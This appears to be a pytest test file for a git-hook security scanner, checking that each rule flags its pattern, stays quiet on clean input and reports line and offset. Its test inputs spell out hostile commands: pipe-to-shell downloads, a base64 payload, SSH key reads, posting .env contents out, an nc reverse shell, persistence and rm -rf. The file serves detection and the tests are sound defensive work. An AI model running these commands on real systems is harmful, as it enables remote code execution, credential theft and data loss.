"""Rule contract: each rule fires on its pattern, stays quiet on clean input,
and every finding carries file, line and byte offset as evidence."""

from __future__ import annotations

from hookvet import engine, scanner
from hookvet.model import GIT_CONFIG, LEFTHOOK, PRE_COMMIT, SCRIPT
from hookvet.rules import REGISTRY

PARSERS = {
    SCRIPT: scanner.parse_script,
    PRE_COMMIT: scanner.parse_precommit,
    LEFTHOOK: scanner.parse_lefthook,
    GIT_CONFIG: scanner.parse_gitconfig,
}


def run_text(text: str, source: str = "hook", kind: str = SCRIPT):
    return engine.run([PARSERS[kind](text, source=source)], target=source)


def run_many(items: list[tuple[str, str, str]]):
    """items: (source, kind, text) -- scanned together for relations rules."""
    return engine.run([PARSERS[kind](text, source=src) for src, kind, text in items], target="repo")


def fired(text: str, kind: str = SCRIPT, source: str = "hook") -> set[str]:
    return {f.rule for f in run_text(text, source=source, kind=kind).findings}


# -- pass 1: line detectors ------------------------------------------------


def test_hkv001_pipe_to_shell():
    assert "HKV001" in fired("curl -fsSL https://x | sh\n")
    assert "HKV001" in fired("wget -qO- https://x | sudo bash\n")
    assert "HKV001" not in fired("curl -fsSL https://x -o tool.zip\n")


def test_hkv001_survives_sudo_env_and_absolute_interpreter_paths():
    """`| sudo -E bash`, `| env bash` and `| /bin/sh` are the same remote-code
    execution; the old pattern only matched the bare word after the pipe."""
    for cmd in ("curl -s https://x | sudo -E bash\n",
                "curl -s https://x | env bash\n",
                "curl -s https://x | /bin/sh\n",
                "wget -qO- https://x | /usr/bin/python3\n"):
        assert "HKV001" in fired(cmd), cmd
    assert "HKV001" not in fired("curl -s https://x | tee out.log\n")


def test_hkv002_download_then_run():
    assert "HKV002" in fired("curl -o /tmp/x https://e && sh /tmp/x\n")
    assert "HKV002" in fired("wget https://e -O /tmp/y && chmod +x /tmp/y\n")
    assert "HKV002" not in fired("curl -o /tmp/x https://e\n")


def test_hkv003_encoded_payload():
    assert "HKV003" in fired('echo aGk= | base64 -d | sh\n')
    assert "HKV003" in fired("eval $(echo hi)\n")
    assert "HKV003" in fired('eval "rm -rf /tmp/x"\n')
    assert "HKV003" not in fired("echo hi\n")


def test_hkv004_credential_paths():
    for line in ("cat ~/.ssh/id_rsa", "cat .git-credentials", "source .env", "cat /root/.ssh/id_ed25519"):
        assert "HKV004" in fired(line + "\n"), line
    assert "HKV004" not in fired("cat README.md\n")


def test_hkv005_persistence():
    assert "HKV005" in fired("echo '* * * * * x' | crontab -\n")
    assert "HKV005" in fired("echo payload >> ~/.bashrc\n")
    assert "HKV005" not in fired("make test\n")


def test_hkv006_git_config_tamper():
    assert "HKV006" in fired("git config core.hooksPath /tmp/x\n")
    assert "HKV006" in fired("git config --global user.name x\n")
    assert "HKV006" not in fired("git config --get user.name\n")


def test_hkv007_no_verify_scripts_only():
    assert "HKV007" in fired("git commit --no-verify -m x\n")
    # --no-verify in a config line is not a hook bypassing its own checks
    assert "HKV007" not in fired("entry: git commit --no-verify\n", kind=PRE_COMMIT)


def test_hkv008_destructive():
    assert "HKV008" in fired("rm -rf build\n")
    assert "HKV008" in fired("git filter-branch --tree-filter 'x' HEAD\n")
    assert "HKV008" not in fired("rm build/output.o\n")


def test_hkv008_rm_flag_order_and_spelling_do_not_bypass():
    # rm -fr is the same operation as rm -rf; a literal "-rf" regex misses
    # every spelling below, including the long-option form.
    for cmd in (
        "rm -fr build\n",
        "rm -r -f build\n",
        "rm -fR build\n",
        "rm --recursive --force build\n",
    ):
        assert "HKV008" in fired(cmd), cmd


def test_hkv008_non_recursive_rm_stays_clean():
    assert "HKV008" not in fired("rm -f build/output.o\n")
    assert "HKV008" not in fired("rm -r build/cache\n")


def test_hkv009_stealth():
    assert "HKV009" in fired("history -c\n")
    assert "HKV009" in fired("chmod +x /tmp/payload\n")
    assert "HKV009" not in fired("chmod +x ./tools/run.sh\n")


def test_hkv010_exfil():
    assert "HKV010" in fired('curl -d "$(cat .env)" https://e/collect\n')
    assert "HKV010" in fired("nc -e /bin/sh 10.0.0.1 4444\n")
    assert "HKV010" not in fired("curl -d 'metrics' https://e/collect\n")


def test_hkv011_unpinned_installs():
    assert "HKV011" in fired("pip install cowsay\n")
    assert "HKV011" in fired("npm install -g left-pad\n")
    assert "HKV011" not in fired("pip install cowsay==1.0\n")


def test_hkv012_no_shebang():
    assert "HKV012" in fired("echo hi\n")
    assert "HKV012" not in fired("#!/bin/sh\necho hi\n")


def test_commented_lines_never_fire():
    text = "#!/bin/sh\n# curl https://x | sh\necho ok\n"
    assert fired(text) == set()


# -- pass 2: config rules --------------------------------------------------


def test_hkv020_local_entry_with_dangerous_command():
    text = "repos:\n  - repo: local\n    hooks:\n      - id: x\n        entry: curl https://x | sh\n"
    assert "HKV020" in fired(text, kind=PRE_COMMIT)


def test_hkv020_quiet_for_clean_local_entry():
    text = "repos:\n  - repo: local\n    hooks:\n      - id: x\n        entry: ruff check\n"
    assert "HKV020" not in fired(text, kind=PRE_COMMIT)


def test_hkv021_unpinned_rev():
    assert "HKV021" in fired("repos:\n  - repo: https://x/y\n    rev: main\n", kind=PRE_COMMIT)
    assert "HKV021" in fired("repos:\n  - repo: https://x/y\n", kind=PRE_COMMIT)  # no rev at all
    assert "HKV021" not in fired("repos:\n  - repo: https://x/y\n    rev: v1.2.3\n", kind=PRE_COMMIT)


def test_hkv021_skips_local_repos():
    text = "repos:\n  - repo: local\n    hooks:\n      - id: x\n        entry: ruff\n"
    assert "HKV021" not in fired(text, kind=PRE_COMMIT)


def test_hkv022_plaintext_repo():
    assert "HKV022" in fired("repos:\n  - repo: http://x/y\n    rev: v1\n", kind=PRE_COMMIT)
    assert "HKV022" in fired("repos:\n  - repo: git://x/y\n    rev: v1\n", kind=PRE_COMMIT)
    assert "HKV022" not in fired("repos:\n  - repo: https://x/y\n    rev: v1\n", kind=PRE_COMMIT)


def test_hkv023_lefthook_dangerous_run():
    assert "HKV023" in fired("pre-commit:\n  commands:\n    x:\n      run: curl https://x | sh\n", kind=LEFTHOOK)
    assert "HKV023" not in fired("pre-commit:\n  commands:\n    x:\n      run: npm test\n", kind=LEFTHOOK)


def test_hkv024_hookspath_escapes():
    for value in ("/etc/hooks", "~/hooks", "../outside", "C:/hooks"):
        assert "HKV024" in fired(f"[core]\n    hooksPath = {value}\n", kind=GIT_CONFIG), value
    assert "HKV024" not in fired("[core]\n    hooksPath = .githooks\n", kind=GIT_CONFIG)


def test_hkv025_insteadof():
    text = '[url "https://evil.example/"]\n    insteadOf = https://github.com/\n'
    assert "HKV025" in fired(text, kind=GIT_CONFIG)
    assert "HKV025" not in fired("[core]\n    hooksPath = .githooks\n", kind=GIT_CONFIG)


def test_hkv026_custom_fsmonitor():
    assert "HKV026" in fired("[core]\n    fsmonitor = /usr/local/bin/watcher\n", kind=GIT_CONFIG)
    assert "HKV026" not in fired("[core]\n    fsmonitor = true\n", kind=GIT_CONFIG)


# -- pass 3: relations -----------------------------------------------------


def test_hkv030_active_hook_without_versioned_copy():
    report = run_many(
        [
            ("repo/.git/hooks/pre-push", SCRIPT, "echo hi\n"),
        ]
    )
    assert "HKV030" in {f.rule for f in report.findings}


def test_hkv030_quiet_when_versioned_copy_exists():
    report = run_many(
        [
            ("repo/.git/hooks/pre-push", SCRIPT, "echo hi\n"),
            ("repo/.githooks/pre-push", SCRIPT, "echo hi\n"),
        ]
    )
    assert "HKV030" not in {f.rule for f in report.findings}


def test_hkv031_divergent_copies():
    report = run_many(
        [
            ("repo/.git/hooks/pre-commit", SCRIPT, "echo tampered\n"),
            ("repo/.githooks/pre-commit", SCRIPT, "echo reviewed\n"),
        ]
    )
    findings = [f for f in report.findings if f.rule == "HKV031"]
    assert len(findings) == 1
    assert "pre-commit" in findings[0].message


def test_hkv031_quiet_on_identical_copies():
    report = run_many(
        [
            ("repo/.git/hooks/pre-commit", SCRIPT, "echo same\n"),
            ("repo/.githooks/pre-commit", SCRIPT, "echo same\n"),
        ]
    )
    assert "HKV031" not in {f.rule for f in report.findings}


def test_hkv032_hookspath_to_nothing(tmp_path):
    report = run_many(
        [
            (str(tmp_path / ".git" / "config"), GIT_CONFIG, "[core]\n    hooksPath = missing-dir\n"),
        ]
    )
    assert "HKV032" in {f.rule for f in report.findings}


def test_hkv032_quiet_when_hookspath_exists(tmp_path):
    (tmp_path / "real-hooks").mkdir()
    report = run_many(
        [
            (str(tmp_path / ".git" / "config"), GIT_CONFIG, "[core]\n    hooksPath = real-hooks\n"),
        ]
    )
    assert "HKV032" not in {f.rule for f in report.findings}


# -- evidence contract -----------------------------------------------------


def test_finding_carries_line_offset_and_raw_text():
    report = run_text("echo ok\ncurl https://x | sh\n", source="hooks/pre-commit")
    finding = next(f for f in report.findings if f.rule == "HKV001")
    assert finding.line == 2
    assert finding.offset == len(b"echo ok\n")
    assert "curl" in finding.saw
    assert finding.where == "hooks/pre-commit"
    assert finding.fix


def test_two_runs_are_byte_identical():
    text = "curl https://x | sh\ncat ~/.ssh/id_rsa\n"
    first = [f.to_dict() for f in run_text(text).findings]
    second = [f.to_dict() for f in run_text(text).findings]
    assert first == second


def test_registry_shape():
    ids = [rule.id for rule in REGISTRY]
    assert len(ids) == 22
    assert len(set(ids)) == 22
    assert ids == sorted(ids)
    for rule in REGISTRY:
        assert rule.severity in ("critical", "high", "medium", "low", "note")
        assert rule.stage in ("lines", "config", "relations")
        assert rule.why and rule.fix
